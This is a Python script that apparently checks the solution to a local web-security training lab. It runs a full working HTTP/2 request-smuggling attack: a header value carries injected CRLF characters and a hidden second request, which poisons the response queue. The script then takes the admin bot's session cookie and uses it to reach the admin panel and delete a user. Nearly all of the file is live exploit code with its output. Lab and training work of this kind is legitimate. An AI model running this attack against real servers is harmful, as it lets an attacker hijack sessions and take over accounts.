#!/usr/bin/env python3
"""
Verify: HTTP/2 request splitting via CRLF injection → response queue
poisoning → capture the admin's post-login session cookie → delete carlos.

Mirrors the official solution:
  1. GET /x (always 404) with an extra H2 header whose VALUE contains
     "\r\n\r\nGET /x HTTP/1.1\r\nHost: <target>" — the downgrade appends
     \r\n\r\n, so this becomes a COMPLETE smuggled request; the response
     queue is poisoned (the smuggled request's response will be served to
     whomever asks next on that connection).
  2. Wait for the admin bot's login (302 + Set-Cookie) to land on the shared
     upstream; then send another /x; the response you get back is the
     ADMIN'S 302 with their new session cookie.
  3. Use the stolen cookie against GET /admin, then /admin/delete?username=carlos.
"""
import socket
import time

import h2.config
import h2.connection
import h2.events

FRONT = ("127.0.0.1", 3700)
AUTHORITY = "academy.lvh.me:3700"
ADMIN_INTERVAL = 10


class H2Client:
    def __init__(self):
        self.sock = socket.create_connection(FRONT, timeout=5)
        self.sock.settimeout(0.3)
        self.conn = h2.connection.H2Connection(
            config=h2.config.H2Configuration(client_side=True,
                                             header_encoding="utf-8"))
        self.conn.initiate_connection()
        self.sock.sendall(self.conn.data_to_send())
        self.statuses = {}
        self.headers = {}
        self.bodies = {}
        self._pump(0.2)

    def _pump(self, secs):
        end = time.time() + secs
        while time.time() < end:
            try:
                data = self.sock.recv(65535)
            except socket.timeout:
                break
            if not data:
                break
            for ev in self.conn.receive_data(data):
                if isinstance(ev, h2.events.ResponseReceived):
                    self.statuses[ev.stream_id] = int(
                        dict(ev.headers)[":status"])
                    self.headers[ev.stream_id] = dict(ev.headers)
                elif isinstance(ev, h2.events.DataReceived):
                    self.conn.acknowledge_received_data(
                        ev.flow_controlled_length, ev.stream_id)
                    self.bodies.setdefault(ev.stream_id, b"")
                    self.bodies[ev.stream_id] += ev.data
            self.sock.sendall(self.conn.data_to_send())

    def send(self, method, path, headers=None, body=b""):
        sid = self.conn.get_next_available_stream_id()
        hdrs = [(":method", method), (":path", path),
                (":scheme", "http"), (":authority", AUTHORITY)]
        hdrs += [(k, v) for k, v in (headers or [])]
        self.conn.send_headers(sid, hdrs)
        if body:
            self.conn.send_data(sid, body, end_stream=True)
        else:
            self.conn.end_stream(sid)
        self.sock.sendall(self.conn.data_to_send())
        deadline = time.time() + 3
        while time.time() < deadline and sid not in self.statuses:
            self._pump(0.2)
        return (self.statuses.get(sid),
                self.headers.get(sid, {}),
                self.bodies.get(sid, b""))

    def send_and_pump(self, method, path, headers=None, wait=1.5):
        """Send without waiting for OUR stream; keep pumping (admin 302 may
        arrive on the shared upstream and be misattributed to this stream)."""
        sid = self.conn.get_next_available_stream_id()
        hdrs = [(":method", method), (":path", path),
                (":scheme", "http"), (":authority", AUTHORITY)]
        hdrs += [(k, v) for k, v in (headers or [])]
        self.conn.send_headers(sid, hdrs)
        self.conn.end_stream(sid)
        self.sock.sendall(self.conn.data_to_send())
        deadline = time.time() + wait
        while time.time() < deadline:
            self._pump(0.2)
        return (self.statuses.get(sid),
                self.headers.get(sid, {}),
                self.bodies.get(sid, b""))

    def close(self):
        self.sock.close()


def smuggle_crlf(target="academy.lvh.me:3700"):
    """Header value with an injected CRLFCRLF + complete smuggled request."""
    return ("bar\r\n\r\nGET /x HTTP/1.1\r\nHost: " + target).encode("latin-1")


def main():
    c = H2Client()
    # 1) poison the response queue on OUR connection (shared upstream)
    st, hdrs, _ = c.send("GET", "/x",
                         headers=[("foo", "bar\r\n\r\nGET /x HTTP/1.1\r\nHost: "
                                          "academy.lvh.me:3700")])
    print("[1] poisoned queue (GET /x + CRLF-injected header) ->", st)

    # 2) keep sending /x until we receive the admin's 302 (Set-Cookie)
    stolen = None
    print(f"[2] waiting for the admin login (bot every {ADMIN_INTERVAL}s)...")
    c._pump(ADMIN_INTERVAL + 1)
    for i in range(12):
        st, hdrs, body = c.send_and_pump("GET", "/x", wait=1.0)
        setcookie = hdrs.get("set-cookie", "")
        print(f"    fetch #{i+1}: {st}")
        if st == 302:
            print(f"    !!! 302 captured; Set-Cookie: {setcookie}")
            m = [s for s in (setcookie.split(";")[0].split("=", 1) if setcookie else [])]
            if setcookie and setcookie.startswith("session="):
                stolen = setcookie.split(";")[0].split("=", 1)[1]
            break
    c.close()

    if not stolen:
        print("\nRESULT: retry (did not capture admin cookie yet)")
        return

    print(f"[3] stolen admin session cookie: {stolen}")

    # 3) access /admin with the stolen cookie, then delete carlos
    c = H2Client()
    st, hdrs, body = c.send("GET", "/admin", headers=[("cookie", f"session={stolen}")])
    print(f"    GET /admin -> {st} (admin panel: {b'Delete' in body})")
    c.close()

    c = H2Client()
    st, hdrs, body = c.send("GET", "/admin/delete?username=carlos",
                            headers=[("cookie", f"session={stolen}")])
    print(f"    GET /admin/delete?username=carlos -> {st} ({body[:40]})")
    c.close()

    # 4) solved banner
    c = H2Client()
    st, hdrs, body = c.send("GET", "/")
    print(f"    GET / -> solved banner: {b'Congratulations' in body}")
    c.close()
    print("\nRESULT: SOLVED")


if __name__ == "__main__":
    main()